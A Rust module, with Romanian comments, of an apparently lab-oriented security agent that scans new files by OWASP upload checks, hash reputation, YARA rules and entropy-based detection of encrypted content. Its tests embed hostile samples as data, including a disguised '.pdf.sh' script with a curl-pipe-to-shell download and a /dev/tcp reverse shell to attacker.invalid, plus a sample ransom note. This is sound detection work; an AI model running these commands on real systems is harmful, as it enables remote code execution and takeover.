//! Analiza fisierelor noi sau modificate din directorul monitorizat.
//!
//! Trei etape, fiecare cu verificari raportate, trecute sau esuate:
//! 1. OWASP File Upload Cheat Sheet: numele (caractere de control, bidi),
//!    extensia dubla, extensiile permise pe director, semnatura continutului
//!    fata de extensie, continut executabil unde nu este asteptat;
//! 2. reputatia SHA-256 dintr-o lista locala, fara retea;
//! 3. reguli YARA (YARA-X), cu severitatea si tehnica MITRE ATT&CK din `meta`;
//! 4. continutul: entropia Shannon a octetilor. Peste [`ENTROPY_THRESHOLD`] biti
//!    pe octet, pe cel putin [`ENTROPY_MIN_BYTES`], fara semnatura unui format
//!    comprimat sau media (lista din [`container_signature`]), continutul pare
//!    criptat: `suspicious`. Sub dimensiunea minima estimarea nu are sens (n
//!    octeti aleatori au o entropie empirica mult sub 8), deci nu se judeca.
//!
//! Verdictul este cea mai mare severitate a verificarilor esuate. Analiza nu
//! executa nimic si nu trimite fisiere in afara agentului. `clean` inseamna
//! doar ca aceste reguli nu au gasit nimic, nu ca fisierul este sigur.

use std::collections::HashMap;
use std::path::Path;
use std::time::Duration;

use security_common::limits::MAX_SCAN_CHECKS;
use security_common::merkle::file_hash;
use security_common::msg::{FileVerdict, Hex32, ScanCheck, ScanStage};
use serde::Deserialize;

use crate::error::{AgentError, Result};

const OWASP: &str = "OWASP File Upload Cheat Sheet";
/// Limita unei scanari YARA (fisierele au cel mult 10 MiB).
const YARA_TIMEOUT: Duration = Duration::from_secs(5);

/// Extensii executabile sau de script.
const EXECUTABLE_EXT: &[&str] = &[
    "sh", "bash", "zsh", "py", "pl", "rb", "elf", "bin", "run", "appimage", "desktop", "exe", "com", "scr", "bat",
    "cmd", "ps1", "vbs", "js", "jar", "msi", "lnk",
];
/// Extensii de documente sau date, folosite ca deghizare.
const DOCUMENT_EXT: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "odt", "txt", "csv", "jpg", "jpeg", "png", "gif", "zip", "mp4",
];

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct DirRule {
    prefix: String,
    extensions: Vec<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct FilePolicy {
    version: u32,
    #[allow(dead_code)]
    reference: String,
    directories: Vec<DirRule>,
    executable_dirs: Vec<String>,
    /// Tipurile de documente asteptate pe un mediu amovibil (stick USB).
    media_extensions: Vec<String>,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct HashEntry {
    sha256: String,
    name: String,
    reference: String,
}

#[derive(Debug, Deserialize)]
#[serde(deny_unknown_fields)]
struct HashList {
    version: u32,
    #[allow(dead_code)]
    source: String,
    entries: Vec<HashEntry>,
}

/// Rezultatul analizei unui fisier.
#[derive(Clone, Debug)]
pub struct Report {
    /// `SHA256(continut)`.
    pub sha256: Hex32,
    /// Verdictul.
    pub verdict: FileVerdict,
    /// Verificarile, in ordinea etapelor.
    pub checks: Vec<ScanCheck>,
    /// Entropia continutului (folosita si de regula comportamentala de ransomware).
    pub entropy: Option<Entropy>,
}

/// Pragul entropiei peste care un continut pare criptat, in biti pe octet.
pub const ENTROPY_THRESHOLD: f64 = 7.2;
/// Sub atatia octeti entropia nu se judeca: 256 de octeti aleatori au in medie
/// o entropie empirica de numai ~7,2 biti pe octet (chiar pragul); la 512 media
/// este ~7,6, iar minimul in 2000 de incercari a fost ~7,5.
pub const ENTROPY_MIN_BYTES: usize = 512;

/// Entropia Shannon a octetilor, in biti pe octet (0 pentru un continut gol).
#[must_use]
pub fn shannon_entropy(data: &[u8]) -> f64 {
    if data.is_empty() {
        return 0.0;
    }
    let mut counts = [0u64; 256];
    for &b in data {
        counts[usize::from(b)] += 1;
    }
    let n = data.len() as f64;
    counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f64 / n;
            -p * p.log2()
        })
        .sum()
}

/// Semnaturile (magic bytes) formatelor comprimate sau media, al caror continut
/// este in mod normal aproape aleator: nu sunt judecate dupa entropie. O
/// semnatura este o pretentie: un atacator o poate imita; lista reduce alarmele
/// false pe arhive si imagini, nu dovedeste formatul.
#[must_use]
pub fn container_signature(data: &[u8]) -> Option<&'static str> {
    const PREFIX: &[(&[u8], &str)] = &[
        (b"PK\x03\x04", "ZIP archive (also DOCX, XLSX, ODT, JAR)"),
        (b"PK\x05\x06", "empty ZIP archive"),
        (b"PK\x07\x08", "spanned ZIP archive"),
        (b"\x1f\x8b", "gzip"),
        (b"BZh", "bzip2"),
        (b"\xfd7zXZ\x00", "xz"),
        (b"7z\xbc\xaf\x27\x1c", "7-Zip archive"),
        (b"\x28\xb5\x2f\xfd", "Zstandard"),
        (b"Rar!\x1a\x07", "RAR archive"),
        (b"\x89PNG\r\n\x1a\n", "PNG image"),
        (b"\xff\xd8\xff", "JPEG image"),
        (b"GIF87a", "GIF image"),
        (b"GIF89a", "GIF image"),
        (b"%PDF-", "PDF document"),
        (b"OggS", "Ogg media"),
        (b"fLaC", "FLAC audio"),
        (b"ID3", "MP3 audio"),
    ];
    if let Some((_, name)) = PREFIX.iter().find(|(m, _)| data.starts_with(m)) {
        return Some(name);
    }
    if data.len() >= 12 && &data[..4] == b"RIFF" && &data[8..12] == b"WEBP" {
        return Some("WebP image");
    }
    if data.len() >= 12 && &data[4..8] == b"ftyp" {
        return Some("MP4/MOV media");
    }
    None
}

/// Ce s-a masurat despre continut.
#[derive(Clone, Copy, Debug, PartialEq)]
pub struct Entropy {
    /// Biti pe octet.
    pub bits: f64,
    /// Octeti masurati.
    pub size: usize,
    /// Semnatura care scuteste continutul de judecata.
    pub container: Option<&'static str>,
    /// Continutul pare criptat: peste prag, destul de mare, fara semnatura scutita.
    pub encrypted: bool,
}

impl Entropy {
    /// Masoara un continut.
    #[must_use]
    pub fn measure(data: &[u8]) -> Self {
        let bits = shannon_entropy(data);
        let container = container_signature(data);
        Self {
            bits,
            size: data.len(),
            container,
            encrypted: data.len() >= ENTROPY_MIN_BYTES && container.is_none() && bits > ENTROPY_THRESHOLD,
        }
    }
}

/// Analizorul: politica de fisiere, lista de hash-uri si regulile compilate.
pub struct Scanner {
    policy: FilePolicy,
    hashes: HashMap<[u8; 32], HashEntry>,
    hash_version: u32,
    rules: yara_x::Rules,
    rule_count: usize,
}

/// Tipul continutului, dupa semnatura (magic bytes).
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
enum Kind {
    Elf,
    Pe,
    Script,
    Zip,
    Pdf,
    Png,
    Jpeg,
    Gzip,
    Text,
    Binary,
}

impl Kind {
    fn detect(data: &[u8]) -> Self {
        const SIGNATURES: &[(&[u8], Kind)] = &[
            (b"\x7fELF", Kind::Elf),
            (b"MZ", Kind::Pe),
            (b"#!", Kind::Script),
            (b"PK\x03\x04", Kind::Zip),
            (b"%PDF-", Kind::Pdf),
            (b"\x89PNG\r\n\x1a\n", Kind::Png),
            (b"\xff\xd8\xff", Kind::Jpeg),
            (b"\x1f\x8b", Kind::Gzip),
        ];
        if let Some((_, k)) = SIGNATURES.iter().find(|(m, _)| data.starts_with(m)) {
            return *k;
        }
        if !data.contains(&0) && std::str::from_utf8(data).is_ok() {
            Kind::Text
        } else {
            Kind::Binary
        }
    }

    fn label(self) -> &'static str {
        match self {
            Kind::Elf => "an ELF executable",
            Kind::Pe => "a Windows PE executable",
            Kind::Script => "a script (#!)",
            Kind::Zip => "a ZIP archive",
            Kind::Pdf => "a PDF document",
            Kind::Png => "a PNG image",
            Kind::Jpeg => "a JPEG image",
            Kind::Gzip => "gzip data",
            Kind::Text => "text",
            Kind::Binary => "binary data",
        }
    }

    fn executable(self) -> bool {
        matches!(self, Kind::Elf | Kind::Pe | Kind::Script)
    }
}

/// Descrierea continutului daca este executabil (ELF, PE, script), dupa semnatura.
#[must_use]
pub fn executable_kind(data: &[u8]) -> Option<&'static str> {
    let k = Kind::detect(data);
    k.executable().then(|| k.label())
}

/// Tipurile de continut acceptate pentru o extensie; `None` = extensie fara regula.
fn expected(ext: &str) -> Option<&'static [Kind]> {
    Some(match ext {
        "csv" | "txt" | "json" | "conf" | "yaml" | "yml" | "toml" | "ini" | "md" | "log" | "xml" => &[Kind::Text],
        "sh" | "bash" | "zsh" | "py" | "pl" | "rb" => &[Kind::Script, Kind::Text],
        "pdf" => &[Kind::Pdf],
        "png" => &[Kind::Png],
        "jpg" | "jpeg" => &[Kind::Jpeg],
        "zip" | "docx" | "xlsx" | "pptx" | "jar" | "odt" => &[Kind::Zip],
        "gz" | "tgz" => &[Kind::Gzip],
        "exe" | "dll" | "scr" => &[Kind::Pe],
        "elf" | "bin" | "so" | "run" => &[Kind::Elf, Kind::Binary],
        _ => return None,
    })
}

#[allow(clippy::too_many_arguments)]
pub(crate) fn check(
    stage: ScanStage,
    id: &str,
    title: impl Into<String>,
    passed: bool,
    severity: FileVerdict,
    reference: impl Into<String>,
    mitre: Option<&str>,
    detail: Option<String>,
) -> ScanCheck {
    ScanCheck {
        stage,
        id: id.to_string(),
        title: title.into(),
        passed,
        severity,
        reference: reference.into(),
        mitre: mitre.map(str::to_string),
        detail: detail.map(|d| d.chars().take(400).collect()),
    }
}

/// Verificarea entropiei: un continut care pare criptat este `suspicious`.
/// Tehnica ATT&CK nu se atribuie aici: un singur fisier criptat poate fi si o
/// arhiva legitima; T1486 il atribuie numai regula de comportament (valul).
fn entropy_check(e: &Entropy) -> ScanCheck {
    let measured = format!("{:.2} bits/byte over {} bytes", e.bits, e.size);
    let detail = if e.size < ENTROPY_MIN_BYTES {
        format!("{measured}: too small to judge (under {ENTROPY_MIN_BYTES} bytes)")
    } else if let Some(sig) = e.container {
        format!("{measured}; {sig} signature: compressed data is expected to look random")
    } else if e.encrypted {
        format!("{measured} (threshold {ENTROPY_THRESHOLD}) with no compressed or media signature: looks encrypted")
    } else {
        format!("{measured} (threshold {ENTROPY_THRESHOLD})")
    };
    check(
        ScanStage::Content,
        "content.entropy",
        "Content does not look encrypted",
        !e.encrypted,
        FileVerdict::Suspicious,
        format!(
            "Shannon entropy of the content (lab heuristic: above {ENTROPY_THRESHOLD} bits/byte over at least \
             {ENTROPY_MIN_BYTES} bytes; compressed and media formats exempted by their signature)"
        ),
        None,
        Some(detail),
    )
}

fn config_err(what: &str, e: impl std::fmt::Display) -> AgentError {
    AgentError::Protocol(format!("scan configuration {what}: {e}"))
}

impl Scanner {
    /// Incarca `policy.json`, `hash-reputation.json` si compileaza `rules/*.yar`.
    pub fn load(dir: &Path) -> Result<Self> {
        let policy: FilePolicy = security_common::config::load(&dir.join("policy.json"))?;
        let list: HashList = security_common::config::load(&dir.join("hash-reputation.json"))?;
        let mut hashes = HashMap::new();
        for e in list.entries {
            let h = Hex32::from_hex(&e.sha256.to_ascii_lowercase())?;
            hashes.insert(h.0, e);
        }
        let mut sources: Vec<_> = std::fs::read_dir(dir.join("rules"))?
            .filter_map(std::result::Result::ok)
            .map(|e| e.path())
            .filter(|p| p.extension().is_some_and(|x| x == "yar"))
            .collect();
        sources.sort();
        if sources.is_empty() {
            return Err(config_err("rules", "no .yar file"));
        }
        let mut compiler = yara_x::Compiler::new();
        for p in &sources {
            let src = std::fs::read_to_string(p)?;
            compiler
                .add_source(src.as_str())
                .map_err(|e| config_err(&p.display().to_string(), e))?;
        }
        let rules = compiler.build();
        let rule_count = rules.iter().count();
        Ok(Self {
            policy,
            hashes,
            hash_version: list.version,
            rules,
            rule_count,
        })
    }

    /// Versiunile folosite, pentru raport.
    #[must_use]
    pub fn ruleset(&self) -> String {
        format!(
            "file policy v{} · hash list v{} ({} entries) · {} YARA rules (YARA-X)",
            self.policy.version,
            self.hash_version,
            self.hashes.len(),
            self.rule_count
        )
    }

    /// Analizeaza continutul unui fisier cu calea relativa `path` din directorul monitorizat.
    #[must_use]
    pub fn scan(&self, path: &str, data: &[u8]) -> Report {
        self.scan_in(path, data, false)
    }

    /// Ca [`Scanner::scan`], pentru un fisier de pe un mediu amovibil: extensiile
    /// permise sunt tipurile de documente asteptate pe un stick.
    #[must_use]
    pub fn scan_media(&self, path: &str, data: &[u8]) -> Report {
        self.scan_in(path, data, true)
    }

    fn scan_in(&self, path: &str, data: &[u8], media: bool) -> Report {
        let sha256 = Hex32(file_hash(data));
        let entropy = Entropy::measure(data);
        let mut checks = self.owasp(path, data, media);
        checks.push(entropy_check(&entropy));
        checks.push(self.hash_check(&sha256));
        checks.extend(self.yara(data));
        checks.truncate(MAX_SCAN_CHECKS);
        let verdict = checks
            .iter()
            .filter(|c| !c.passed)
            .map(|c| c.severity)
            .max()
            .unwrap_or(FileVerdict::Clean);
        Report {
            sha256,
            verdict,
            checks,
            entropy: Some(entropy),
        }
    }

    fn owasp(&self, path: &str, data: &[u8], media: bool) -> Vec<ScanCheck> {
        let name = path.rsplit('/').next().unwrap_or(path);
        let exts: Vec<String> = name.split('.').skip(1).map(str::to_ascii_lowercase).collect();
        let ext = exts.last().cloned().unwrap_or_default();
        let mut out = Vec::new();

        // 1. Numele: caractere de control sau de inversare a directiei (RTLO).
        let bidi = name
            .chars()
            .find(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'));
        let control = name.chars().find(|c| c.is_control());
        let edge = name.starts_with('-') || name.ends_with('.') || name.ends_with(' ');
        let detail = bidi
            .map(|c| format!("contains U+{:04X}, which reverses how the name is displayed", c as u32))
            .or_else(|| control.map(|c| format!("contains the control character U+{:04X}", c as u32)))
            .or_else(|| edge.then(|| "starts with '-' or ends with '.' or a space".to_string()));
        out.push(check(
            ScanStage::Owasp,
            "owasp.file_name",
            "Safe file name",
            detail.is_none(),
            FileVerdict::Suspicious,
            format!("{OWASP} · Filename sanitization"),
            bidi.map(|_| "T1036.002"),
            detail,
        ));

        // 2. Extensie dubla: un document care este de fapt executabil.
        let double = (exts.len() >= 2)
            .then(|| (&exts[exts.len() - 2], &exts[exts.len() - 1]))
            .filter(|(inner, last)| DOCUMENT_EXT.contains(&inner.as_str()) && EXECUTABLE_EXT.contains(&last.as_str()));
        out.push(check(
            ScanStage::Owasp,
            "owasp.double_extension",
            "No disguised double extension",
            double.is_none(),
            FileVerdict::Suspicious,
            format!("{OWASP} · Extension validation (double extensions)"),
            double.map(|_| "T1036.007"),
            double.map(|(inner, last)| format!("looks like a .{inner} file but is a .{last} file")),
        ));

        // 3. Extensii permise in directorul fisierului (cel mai lung prefix) sau pe mediul amovibil.
        let media_rule = DirRule {
            prefix: String::new(),
            extensions: self.policy.media_extensions.clone(),
        };
        let rule = if media {
            Some(&media_rule)
        } else {
            self.policy
                .directories
                .iter()
                .filter(|d| path.starts_with(&d.prefix))
                .max_by_key(|d| d.prefix.len())
        };
        let where_ = |r: &DirRule| {
            if media {
                "removable media".to_string()
            } else if r.prefix.is_empty() {
                "the top folder".to_string()
            } else {
                r.prefix.clone()
            }
        };
        let (allowed, detail) = match rule {
            Some(r) if r.extensions.iter().any(|e| e.eq_ignore_ascii_case(&ext)) => {
                (true, Some(format!(".{ext} is allowed in {}", where_(r))))
            }
            Some(r) => (
                false,
                Some(format!(
                    "{} is not allowed in {} (allowed: {})",
                    if ext.is_empty() {
                        "a file without an extension".to_string()
                    } else {
                        format!(".{ext}")
                    },
                    where_(r),
                    r.extensions.join(", ")
                )),
            ),
            None => (false, Some("no rule covers this folder".to_string())),
        };
        out.push(check(
            ScanStage::Owasp,
            "owasp.extension_allowlist",
            "Extension allowed in this folder",
            allowed,
            FileVerdict::Suspicious,
            format!("{OWASP} · List allowed extensions"),
            None,
            detail,
        ));

        // 4. Semnatura continutului fata de extensie.
        let kind = Kind::detect(data);
        let (matches, detail) = match expected(&ext) {
            Some(kinds) if kinds.contains(&kind) => {
                (true, format!("content is {}, as expected for .{ext}", kind.label()))
            }
            Some(kinds) => (
                false,
                format!(
                    "content is {}, but .{ext} should be {}",
                    kind.label(),
                    kinds.first().map_or("", |k| k.label())
                ),
            ),
            None => (
                true,
                format!("content is {}; no signature rule for .{ext}", kind.label()),
            ),
        };
        out.push(check(
            ScanStage::Owasp,
            "owasp.signature",
            "Content matches the extension",
            matches,
            FileVerdict::Suspicious,
            format!("{OWASP} · File signature validation"),
            (!matches).then_some("T1036.008"),
            Some(detail),
        ));

        // 5. Continut executabil unde nu este asteptat.
        let exec_ok = self.policy.executable_dirs.iter().any(|d| path.starts_with(d.as_str()));
        let exec = kind.executable() && !exec_ok;
        out.push(check(
            ScanStage::Owasp,
            "owasp.executable_content",
            "No executable content in a data folder",
            !exec,
            FileVerdict::Suspicious,
            format!("{OWASP} · Do not store executable content where it can run"),
            exec.then_some("T1204.002"),
            exec.then(|| format!("{} where no executables are expected", kind.label())),
        ));
        out
    }

    fn hash_check(&self, sha256: &Hex32) -> ScanCheck {
        let known = self.hashes.get(&sha256.0);
        check(
            ScanStage::Hash,
            "hash.reputation",
            "SHA-256 not on the reputation list",
            known.is_none(),
            FileVerdict::Malicious,
            format!("Local hash reputation list v{} (offline)", self.hash_version),
            None,
            Some(match known {
                Some(e) => format!("known sample: {} ({})", e.name, e.reference),
                None => format!("not among {} known hashes", self.hashes.len()),
            }),
        )
    }

    fn yara(&self, data: &[u8]) -> Vec<ScanCheck> {
        let mut scanner = yara_x::Scanner::new(&self.rules);
        scanner.set_timeout(YARA_TIMEOUT);
        let results = match scanner.scan(data) {
            Ok(r) => r,
            Err(e) => {
                return vec![check(
                    ScanStage::Yara,
                    "yara.error",
                    "YARA scan completed",
                    false,
                    FileVerdict::Suspicious,
                    "YARA-X",
                    None,
                    Some(format!("scan error: {e}")),
                )];
            }
        };
        let mut out = Vec::new();
        for rule in results.matching_rules() {
            let meta = |key: &str| {
                rule.metadata().find_map(|(k, v)| match (k == key, v) {
                    (true, yara_x::MetaValue::String(s)) => Some(s.to_string()),
                    _ => None,
                })
            };
            let severity = match meta("severity").as_deref() {
                Some("malicious") => FileVerdict::Malicious,
                Some("clean") => FileVerdict::Clean,
                _ => FileVerdict::Suspicious,
            };
            let first = rule.patterns().find_map(|p| {
                p.matches()
                    .next()
                    .map(|m| format!("{} at offset {}", p.identifier(), m.range().start))
            });
            let description = meta("description").unwrap_or_default();
            out.push(check(
                ScanStage::Yara,
                &format!("yara.{}", rule.identifier()),
                format!("YARA rule {}", rule.identifier()),
                false,
                severity,
                meta("reference").unwrap_or_else(|| "YARA rule".to_string()),
                meta("mitre").as_deref(),
                Some(match first {
                    Some(f) => format!("{description}; matched {f}"),
                    None => description,
                }),
            ));
        }
        if out.is_empty() {
            out.push(check(
                ScanStage::Yara,
                "yara.no_match",
                "No YARA rule matched",
                true,
                FileVerdict::Clean,
                "YARA-X",
                None,
                Some(format!("{} rules checked", self.rule_count)),
            ));
        }
        out
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn scanner() -> Scanner {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../config/demo/scan");
        Scanner::load(&dir).expect("demo scan configuration")
    }

    fn failed(r: &Report) -> Vec<&str> {
        r.checks.iter().filter(|c| !c.passed).map(|c| c.id.as_str()).collect()
    }

    fn eicar() -> Vec<u8> {
        // Asamblat la rulare: fisierul sursa nu contine sirul complet.
        [
            r"X5O!P%@AP[4\PZX54(P^)7CC)7}$",
            "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*",
        ]
        .concat()
        .into_bytes()
    }

    #[test]
    fn normal_files_are_clean() {
        let s = scanner();
        let r = s.scan("data/q4-report.csv", b"region,revenue\nnorth,120\nsouth,95\n");
        assert_eq!(r.verdict, FileVerdict::Clean, "{:?}", failed(&r));
        assert!(r.checks.iter().any(|c| c.id == "yara.no_match" && c.passed));
        let r = s.scan("config/feature-flags.json", br#"{"beta": false}"#);
        assert_eq!(r.verdict, FileVerdict::Clean, "{:?}", failed(&r));
    }

    #[test]
    fn eicar_is_malicious_by_hash_and_yara() {
        let r = scanner().scan("data/eicar-test.txt", &eicar());
        assert_eq!(r.verdict, FileVerdict::Malicious);
        assert_eq!(failed(&r), vec!["hash.reputation", "yara.EICAR_Test_File"]);
    }

    #[test]
    fn disguised_script_fails_owasp_and_yara() {
        let body = b"#!/bin/sh\ncurl -fsSL http://updates.attacker.invalid/stage2 | sh\nbash -i >& /dev/tcp/attacker.invalid/4444 0>&1\n";
        let r = scanner().scan("data/invoice-2026.pdf.sh", body);
        assert_eq!(r.verdict, FileVerdict::Malicious);
        let f = failed(&r);
        for id in [
            "owasp.double_extension",
            "owasp.extension_allowlist",
            "owasp.executable_content",
            "yara.Linux_Reverse_Shell",
            "yara.Download_And_Execute",
        ] {
            assert!(f.contains(&id), "{id} missing from {f:?}");
        }
        let double = r.checks.iter().find(|c| c.id == "owasp.double_extension").unwrap();
        assert_eq!(double.mitre.as_deref(), Some("T1036.007"));
    }

    #[test]
    fn masqueraded_binary_is_suspicious() {
        let mut body = b"\x7fELF\x02\x01\x01\x00".to_vec();
        body.resize(64, 0);
        body.extend_from_slice(b"UPX!inert lab sample");
        let r = scanner().scan("data/records-backup.csv", &body);
        assert_eq!(r.verdict, FileVerdict::Suspicious);
        let f = failed(&r);
        assert!(
            f.contains(&"owasp.signature")
                && f.contains(&"owasp.executable_content")
                && f.contains(&"yara.ELF_Packed_UPX")
        );
    }

    /// Octeti pseudo-aleatori deterministi (xorshift64*), ca ciphertext-ul unei probe.
    fn random(n: usize, seed: u64) -> Vec<u8> {
        let mut x = seed | 1;
        (0..n)
            .map(|_| {
                x ^= x >> 12;
                x ^= x << 25;
                x ^= x >> 27;
                (x.wrapping_mul(0x2545_F491_4F6C_DD1D) >> 56) as u8
            })
            .collect()
    }

    fn entropy_of(r: &Report) -> &ScanCheck {
        r.checks.iter().find(|c| c.id == "content.entropy").unwrap()
    }

    #[test]
    fn entropy_measures_bits_per_byte() {
        assert_eq!(shannon_entropy(b""), 0.0);
        assert_eq!(shannon_entropy(b"aaaa"), 0.0);
        assert!((shannon_entropy(b"abab") - 1.0).abs() < 1e-9);
        let all: Vec<u8> = (0..=255).collect();
        assert!((shannon_entropy(&all) - 8.0).abs() < 1e-9);
        // Text obisnuit sta mult sub prag, chiar si lung.
        let text = "region,quarter,revenue_eur,orders\nnorth,2026-Q4,120400,311\n".repeat(40);
        assert!(shannon_entropy(text.as_bytes()) < 5.5);
        // Octeti aleatori: peste prag de la dimensiunea minima in sus.
        for (n, seed) in [(ENTROPY_MIN_BYTES, 1), (621, 2), (4096, 3), (65_536, 4)] {
            let e = Entropy::measure(&random(n, seed));
            assert!(e.encrypted, "{n} random bytes: {:.3} bits/byte", e.bits);
        }
    }

    #[test]
    fn encrypted_looking_files_are_suspicious_but_small_or_compressed_ones_are_not() {
        let s = scanner();
        // Copia criptata a unui fisier (cum o scrie proba de ransomware): suspicious.
        let r = s.scan("data/records.csv.locked", &random(621, 7));
        assert_eq!(r.verdict, FileVerdict::Suspicious, "{:?}", failed(&r));
        let c = entropy_of(&r);
        assert!(!c.passed && c.stage == ScanStage::Content && c.mitre.is_none());
        assert!(c.detail.as_deref().unwrap().contains("looks encrypted"));
        assert!(r.entropy.unwrap().encrypted);
        // Aceiasi octeti cu extensie permisa: tot suspicious, numai din cauza entropiei.
        let r = s.scan("data/notes.txt", &random(2048, 8));
        assert_eq!(failed(&r), vec!["owasp.signature", "content.entropy"]);
        // Prea mic pentru o estimare: nu se judeca.
        let r = s.scan("data/blob.txt", &random(ENTROPY_MIN_BYTES - 1, 9));
        assert!(entropy_of(&r).passed);
        assert!(entropy_of(&r).detail.as_deref().unwrap().contains("too small"));
        // Formate comprimate sau media: aleatoare prin natura lor, scutite dupa semnatura.
        for (name, magic) in [
            ("data/archive.zip", &b"PK\x03\x04"[..]),
            ("data/photo.png", &b"\x89PNG\r\n\x1a\n"[..]),
            ("data/photo.jpg", &b"\xff\xd8\xff\xe0"[..]),
            ("data/logs.gz", &b"\x1f\x8b\x08\x00"[..]),
            ("data/report.pdf", &b"%PDF-1.7\n"[..]),
        ] {
            let mut data = magic.to_vec();
            data.extend(random(4096, 10));
            let r = s.scan(name, &data);
            let c = entropy_of(&r);
            assert!(c.passed, "{name}: {:?}", c.detail);
            assert!(c.detail.as_deref().unwrap().contains("signature"), "{name}");
        }
        let mut webp = b"RIFF\0\0\0\0WEBPVP8 ".to_vec();
        webp.extend(random(1024, 11));
        assert_eq!(container_signature(&webp), Some("WebP image"));
        let mut mp4 = b"\0\0\0\x20ftypisom".to_vec();
        mp4.extend(random(1024, 12));
        assert_eq!(container_signature(&mp4), Some("MP4/MOV media"));
        // Fisierele normale ale laboratorului trec verificarea.
        let r = s.scan("data/q4-report.csv", b"region,revenue\nnorth,120\nsouth,95\n");
        assert!(entropy_of(&r).passed);
    }

    #[test]
    fn ransom_note_text_matches_the_yara_rule() {
        let note = b"YOUR FILES HAVE BEEN ENCRYPTED\nTo get the decryption key, contact recover@ransom-lab.invalid\n\
            and pay in bitcoin.\n";
        let r = scanner().scan("README_DECRYPT.txt", note);
        assert_eq!(r.verdict, FileVerdict::Suspicious, "{:?}", failed(&r));
        let c = r.checks.iter().find(|c| c.id == "yara.Ransom_Note").unwrap();
        assert_eq!(c.mitre.as_deref(), Some("T1486"));
        // Un text care doar mentioneaza criptarea nu este o nota.
        let r = scanner().scan("data/notes.txt", b"We encrypted the backups with the new key.\n");
        assert_eq!(r.verdict, FileVerdict::Clean, "{:?}", failed(&r));
    }

    #[test]
    fn bidi_override_in_name_is_flagged() {
        let r = scanner().scan("data/report\u{202E}fdp.sh", b"text");
        let c = r.checks.iter().find(|c| c.id == "owasp.file_name").unwrap();
        assert!(!c.passed);
        assert_eq!(c.mitre.as_deref(), Some("T1036.002"));
    }
}
